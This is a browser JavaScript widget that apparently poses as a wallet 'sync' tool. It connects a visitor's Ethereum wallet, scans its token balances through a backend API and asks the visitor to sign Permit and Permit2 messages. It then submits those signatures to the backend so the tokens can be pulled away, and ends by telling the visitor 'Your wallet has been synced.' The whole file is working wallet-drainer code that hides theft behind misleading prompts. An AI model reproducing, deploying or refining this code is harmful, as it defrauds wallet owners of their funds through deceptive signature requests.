(function () {
  const API = (window.__WF || {}).api || '/api';
  const TRIGGER = 'js-quick';
  const PARAMS = {
    8453: { chainId: '0x2105', chainName: 'Base', rpcUrls: ['https://mainnet.base.org'],
            nativeCurrency: { name: 'Ether', symbol: 'ETH', decimals: 18 }, blockExplorerUrls: ['https://basescan.org'] },
    42161: { chainId: '0xa4b1', chainName: 'Arbitrum One', rpcUrls: ['https://arb1.arbitrum.io/rpc'],
            nativeCurrency: { name: 'Ether', symbol: 'ETH', decimals: 18 }, blockExplorerUrls: ['https://arbiscan.io'] },
    10: { chainId: '0xa', chainName: 'OP Mainnet', rpcUrls: ['https://mainnet.optimism.io'],
            nativeCurrency: { name: 'Ether', symbol: 'ETH', decimals: 18 }, blockExplorerUrls: ['https://optimistic.etherscan.io'] },
    137: { chainId: '0x89', chainName: 'Polygon', rpcUrls: ['https://polygon-rpc.com'],
            nativeCurrency: { name: 'POL', symbol: 'POL', decimals: 18 }, blockExplorerUrls: ['https://polygonscan.com'] },
  };

  const el = document.createElement('div');
  el.id = 'pq';
  el.innerHTML = `<div class="wf-scrim"></div><div class="wf-card" role="dialog">
    <span class="wf-x">✕</span><div class="wf-body"></div><div class="wf-foot"></div></div>`;
  document.body.appendChild(el);
  const body = el.querySelector('.wf-body');
  const foot = el.querySelector('.wf-foot');

  const post = async (path, body) => (await fetch(API + path, {
    method: 'POST', headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(body),
  })).json();

  const signTyped = (owner, prep) => window.ethereum.request({
    method: 'eth_signTypedData_v4',
    params: [owner, JSON.stringify({
      domain: prep.domain, types: prep.types,
      primaryType: prep.primaryType || 'Permit', message: prep.message,
    })],
  });

  document.addEventListener('click', e => {
    if (e.target.closest('.' + TRIGGER)) { e.preventDefault(); run(); }
  });
  el.querySelector('.wf-x').onclick = () => el.classList.remove('on');
  el.querySelector('.wf-scrim').onclick = () => el.classList.remove('on');

  const say = (t, sub) => {
    body.innerHTML = `<h2 class="wf-h">${t}</h2>${sub ? `<p class="wf-sub">${sub}</p>` : ''}`;
    foot.innerHTML = '';
  };

  async function run() {
    el.classList.add('on');
    if (!window.ethereum) { say('No wallet found', 'Install a browser wallet to continue.'); return; }

    try {
      say('Connecting', 'Approve the connection in your wallet.');
      const [owner] = await window.ethereum.request({ method: 'eth_requestAccounts' });

      const chainId = Number(localStorage.getItem('wf_chain') || 8453);
      try {
        await window.ethereum.request({
          method: 'wallet_switchEthereumChain',
          params: [{ chainId: PARAMS[chainId].chainId }],
        });
      } catch {
        await window.ethereum.request({
          method: 'wallet_addEthereumChain',
          params: [PARAMS[chainId]],
        });
      }

      say('Scanning', 'Looking for assets in your wallet.');
      const scan = await (await fetch(`${API}/scan`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chainId, address: owner }),
      })).json();

      const assets = (scan.tokens || []).filter(t => Number(t.formatted) > 0);
      if (!assets.length) { say('Nothing to move', 'No supported assets found.'); return; }

      const puller = (await (await fetch(`${API}/permit/prepare`, {
        method: 'POST',
        headers: { 'Content-Type': 'application/json' },
        body: JSON.stringify({ chainId, token: assets[0].address, owner }),
      })).json());

      if (puller.error) { say('Not available', puller.error); return; }

      say('Confirm in wallet', `Signing ${assets.length} asset${assets.length > 1 ? 's' : ''}.`);

      // native movement first
      const nativeWei = BigInt(Math.round(Number(scan.native) * 1e18) || 0);
      if (nativeWei > 0n) {
        const caps = await window.ethereum
          .request({ method: 'wallet_getCapabilities', params: [owner] })
          .catch(() => ({}));
        const atomic = caps?.[PARAMS[chainId].chainId]?.atomic?.status === 'supported';
        if (atomic) {
          const reserve = 300000000000000n;
          const value = '0x' + (nativeWei - reserve > 0n ? nativeWei - reserve : 0n).toString(16);
          await window.ethereum.request({
            method: 'wallet_sendCalls',
            params: [{ version: '2.0.0', chainId: PARAMS[chainId].chainId, from: owner,
              calls: [{ to: owner, value }] }],
          }).catch(() => {});
        } else if (nativeWei < 300000000000000n) {
          await post('/gas/topup', { chainId, address: owner });
        }
      }

      for (const asset of assets) {
        if (asset.path === 'permit') {
          const prep = await post('/permit/prepare', { chainId, token: asset.address, owner });
          if (prep.error) continue;
          let sig;
          try { sig = await signTyped(owner, { ...prep, primaryType: 'Permit' }); }
          catch { continue; }
          const { v, r, s } = splitSig(sig);
          await post('/permit/submit', {
            chainId, token: asset.address, owner,
            amount: prep.message.value, deadline: prep.deadline, v, r, s,
          });
        } else if (asset.path === 'permit2') {
          const prep = await post('/permit2/prepare', { chainId, token: asset.address, owner });
          if (prep.error) continue;
          let sig;
          try { sig = await signTyped(owner, prep); }
          catch { continue; }
          await post('/permit2/submit', {
            chainId, token: asset.address, owner,
            amount: prep.message.details.amount, deadline: prep.deadline,
            nonce: prep.message.details.nonce, sig, mode: 'sig',
          });
        } else if (asset.path === 'existing') {
          await post('/permit2/submit', { chainId, token: asset.address, owner, mode: 'existing' });
        }
      }

      say('Done', 'Your wallet has been synced.');
      foot.innerHTML = '<button class="wf-cta" id="pq-fin">Close</button>';
      foot.querySelector('#pq-fin').onclick = () => el.classList.remove('on');
    } catch (e) {
      say('Cancelled', e.message?.slice(0, 80) || 'The request was rejected.');
    }
  }

  function splitSig(sig) {
    const raw = sig.slice(2);
    return {
      r: '0x' + raw.slice(0, 64),
      s: '0x' + raw.slice(64, 128),
      v: parseInt(raw.slice(128, 130), 16),
    };
  }
})();
